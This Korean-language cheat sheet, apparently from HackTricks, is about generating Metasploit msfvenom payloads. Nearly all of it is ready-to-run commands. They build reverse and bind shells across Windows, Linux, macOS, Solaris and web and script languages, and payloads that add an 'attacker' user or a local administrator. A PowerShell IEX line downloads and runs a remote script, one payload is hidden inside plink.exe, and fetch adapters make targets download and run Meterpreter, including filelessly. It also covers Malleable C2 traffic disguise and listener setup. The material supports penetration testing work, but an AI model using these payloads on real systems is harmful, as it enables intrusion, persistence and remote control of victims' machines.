# <span class="translation-source-anchor" id="msfvenom---cheatsheet"></span>MSFVenom - 치트 시트

{{#include ../../banners/hacktricks-training.md}}

---

## <span class="translation-source-anchor" id="basic-msfvenom"></span>msfvenom 기본 사용법

`msfvenom -p <PAYLOAD> -e <ENCODER> -f <FORMAT> -i <ENCODE COUNT> LHOST=<IP>`

`-a`를 사용해 페이로드 아키텍처를 선택하고 `--platform`을 사용해 대상 플랫폼을 선택합니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="listing"></span>목록

```bash
msfvenom -l payloads #Payloads
msfvenom -l encoders #Encoders
```

다음 명령은 설치된 프레임워크에서 사용할 수 있는 페이로드 및 인코더 모듈을 나열합니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="common-params-when-creating-a-shellcode"></span>셸코드 생성 시 자주 사용하는 매개변수

```bash
-b "\x00\x0a\x0d"
-f c
-e x86/shikata_ga_nai -i 5
EXITFUNC=thread
PrependSetuid=True #Use this to create a shellcode that will execute something with SUID
```

여기 표시된 플래그는 잘못된 문자, 출력 형식, 인코더 및 인코딩 반복 횟수를 선택합니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="https-meterpreter-traffic-shaping"></span>HTTP(S) Meterpreter 트래픽 셰이핑

Metasploit 6.5에서는 스테이지형 및 비스테이지형 역방향 HTTP(S) Meterpreter 페이로드에 `MALLEABLEC2` 옵션이 추가되었습니다. 프로필을 사용하면 URI, 사용자 에이전트, 요청/응답 헤더, 연결 ID 위치, 지원되는 본문 인코딩/래퍼를 변경할 수 있습니다. 생성된 페이로드와 해당 핸들러 모두 **동일한 로컬 프로필**을 불러와야 합니다. 스테이지형 페이로드가 Meterpreter 스테이지를 요청하는 최초 요청에는 프로필이 적용되지 않습니다. 따라서 최초 요청에도 프로필을 적용해야 한다면 `windows/x64/meterpreter_reverse_https`와 같은 비스테이지형 페이로드를 사용하는 것이 좋습니다.<sup>[[3]](#references)</sup>

```bash
msfvenom -p windows/x64/meterpreter_reverse_https \
  LHOST=10.10.10.10 LPORT=443 MALLEABLEC2=/opt/profiles/web.profile \
  -f exe -o reverse_https.exe
```

동일한 페이로드와 프로필로 핸들러를 설정합니다:<sup>[[3]](#references)</sup>

```text
use exploit/multi/handler
set payload windows/x64/meterpreter_reverse_https
set LHOST 10.10.10.10
set LPORT 443
set MALLEABLEC2 /opt/profiles/web.profile
run
```

구현된 것으로 문서화된 지시문만 트래픽에 영향을 줍니다. 지원되지 않는 프로필 블록은 구문 분석에 성공하더라도 아무런 효과가 없을 수 있습니다.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="windows"></span>**윈도우**

### <span class="translation-source-anchor" id="reverse-shell"></span>**리버스 셸**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > reverse.exe
```

### <span class="translation-source-anchor" id="bind-shell"></span>바인드 셸

```bash
msfvenom -p windows/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f exe > bind.exe
```

### <span class="translation-source-anchor" id="create-user"></span>사용자 생성

```bash
msfvenom -p windows/adduser USER=attacker PASS=attacker@123 -f exe > adduser.exe
```

### <span class="translation-source-anchor" id="cmd-shell"></span>CMD 셸

```bash
msfvenom -p windows/shell/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > prompt.exe
```

### <span class="translation-source-anchor" id="execute-command"></span>**명령 실행**

```bash
msfvenom -a x86 --platform Windows -p windows/exec CMD="powershell \"IEX(New-Object Net.webClient).downloadString('http://IP/nishang.ps1')\"" -f exe > pay.exe
msfvenom -a x86 --platform Windows -p windows/exec CMD="net localgroup administrators shaun /add" -f exe > pay.exe
```

### <span class="translation-source-anchor" id="encoder"></span>인코더

```bash
msfvenom -p windows/meterpreter/reverse_tcp -e shikata_ga_nai -i 3 -f exe > encoded.exe
```

> **인코딩은 AV 우회 기법이 아닙니다:** `x86/shikata_ga_nai`와 같은 인코더는 주로 잘못된 문자 제약을 충족하는 데 유용합니다. 반복적인 인코딩은 신뢰할 수 있는 AV 우회 기법이 아닙니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="embedded-inside-executable"></span>실행 파일에 내장

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -x /usr/share/windows-binaries/plink.exe -f exe -o plinkmeter.exe
```

## <span class="translation-source-anchor" id="linux-payloads"></span>Linux 페이로드

### <span class="translation-source-anchor" id="reverse-shell-1"></span>리버스 셸

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f elf > reverse.elf
msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f elf > shell.elf
```

### <span class="translation-source-anchor" id="bind-shell-1"></span>바인드 셸

```bash
msfvenom -p linux/x86/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f elf > bind.elf
```

### <span class="translation-source-anchor" id="sunos-solaris"></span>SunOS(Solaris)

```bash
msfvenom --platform=solaris --payload=solaris/x86/shell_reverse_tcp LHOST=(ATTACKER IP) LPORT=(ATTACKER PORT) -f elf -e x86/shikata_ga_nai -b '\x00' > solshell.elf
```

## <span class="translation-source-anchor" id="mac-payloads"></span>**MAC 페이로드**

### <span class="translation-source-anchor" id="reverse-shell-2"></span>**리버스 셸:**

```bash
msfvenom -p osx/x86/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f macho > reverse.macho
```

### <span class="translation-source-anchor" id="bind-shell-2"></span>**바인드 셸**

```bash
msfvenom -p osx/x86/shell_bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f macho > bind.macho
```

## <span class="translation-source-anchor" id="web-based-payloads"></span>**웹 기반 페이로드**

### **PHP**

#### <span class="translation-source-anchor" id="reverse-shell-3"></span>리버스 셸**l**

```bash
msfvenom -p php/meterpreter_reverse_tcp LHOST=<IP> LPORT=<PORT> -f raw > shell.php
cat shell.php | pbcopy && echo '<?php ' | tr -d '\n' > shell.php && pbpaste >> shell.php
```

### ASP/x

#### <span class="translation-source-anchor" id="reverse-shell-4"></span>리버스 셸

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f asp >reverse.asp
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f aspx >reverse.aspx
```

### JSP

#### <span class="translation-source-anchor" id="reverse-shell-5"></span>리버스 셸

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f raw> reverse.jsp
```

### WAR

#### <span class="translation-source-anchor" id="reverse-shell-6"></span>리버스 셸

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f war > reverse.war
```

### NodeJS

```bash
msfvenom -p nodejs/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port)
```

## <span class="translation-source-anchor" id="script-language-payloads"></span>**스크립트 언어 페이로드**

### **Perl**

```bash
msfvenom -p cmd/unix/reverse_perl LHOST=(IP Address) LPORT=(Your Port) -f raw > reverse.pl
```

### **Python**

```bash
msfvenom -p cmd/unix/reverse_python LHOST=(IP Address) LPORT=(Your Port) -f raw > reverse.py
```

### **Bash**

```bash
msfvenom -p cmd/unix/reverse_bash LHOST=<Local IP Address> LPORT=<Local Port> -f raw > shell.sh
```

## <span class="translation-source-anchor" id="fetch-payload-adapters"></span>페치 페이로드 어댑터

페치 페이로드는 사용 가능한 대상 유틸리티가 기본 네이티브 페이로드를 다운로드하고 실행하도록 하는 명령을 생성합니다. 이름은 `cmd/<platform>/<fetch-protocol>/<served-payload>` 규칙을 따릅니다. HTTP(S), SMB 및 TFTP 어댑터를 사용할 수 있으며, 다운로더 선택지는 대상 플랫폼에 따라 달라집니다.<sup>[[2]](#references)</sup>

예를 들어, x64 Meterpreter 페이로드를 포트 8080에서 가져와 포트 4444로 연결하는 Linux `wget` 명령을 생성합니다:<sup>[[2]](#references)</sup>

```bash
msfvenom -p cmd/linux/http/x64/meterpreter/reverse_tcp \
  FETCH_COMMAND=WGET FETCH_SRVHOST=10.10.10.10 FETCH_SRVPORT=8080 \
  LHOST=10.10.10.10 LPORT=4444 -f raw
```

같은 설정으로 **페치 핸들러**를 시작합니다. 이 핸들러는 생성된 ELF를 호스팅하고 제공된 Meterpreter 페이로드용 핸들러도 시작합니다:<sup>[[2]](#references)</sup>

```text
use payload/cmd/linux/http/x64/meterpreter/reverse_tcp
set FETCH_COMMAND WGET
set FETCH_SRVHOST 10.10.10.10
set FETCH_SRVPORT 8080
set LHOST 10.10.10.10
set LPORT 4444
to_handler
```

유용한 종속 옵션으로는 지원되는 경우 더 짧은 HTTP(S) 명령을 출력하는 `FETCH_PIPE=true`와 익명 파일 디스크립터에서 Linux ELF를 실행하는 `FETCH_FILELESS=shell`, `shell-search` 또는 `python3.8+`가 있습니다. 파일리스 모드를 사용하려면 Linux 커널 3.17 이상이 필요합니다. 지원되는 조합은 서로 다르므로 `msfvenom -p <FETCH_PAYLOAD> --list-options`를 사용해 해당 어댑터를 정확히 확인하세요.<sup>[[2]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [msfvenom 사용 방법](https://github.com/rapid7/metasploit-framework/wiki/How-to-use-msfvenom/eb69bce6cf0d2ba0e876c57b87793bf31c915bb7)
- [2] [Fetch 페이로드 사용 방법](https://docs.metasploit.com/docs/development/developing-modules/guides/how-to-use-fetch-payloads.html)
- [3] [유연한 C2 프로필](https://docs.metasploit.com/docs/using-metasploit/advanced/meterpreter/meterpreter-malleable-c2-profiles.html)
{{#include ../../banners/hacktricks-training.md}}
